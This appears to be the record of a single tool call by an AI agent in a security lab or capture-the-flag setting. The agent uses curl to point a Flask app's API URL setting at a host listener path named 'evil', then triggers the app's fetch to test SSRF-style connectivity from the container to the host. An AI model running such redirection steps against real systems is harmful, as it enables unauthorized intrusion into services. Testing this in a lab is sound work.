# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"把 API URL 设为宿主监听器，然后触发 flask_app /app 的 fetch，验证容器到宿主连通性","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s 'http://127.0.0.1:32887/api/set?url=http%3A%2F%2F172.20.0.1%3A8899%2Fevil'\necho\necho '--- trigger /app ---'\ncurl -s -m 8 -o /dev/null -w '%{http_code}\\n' http://172.23.0.4:8080/app\necho '--- fetch log ---'\ncat /tmp/fetch_log.txt","timeout":20},"identifier":"trigger_app_fetch_host"}
```

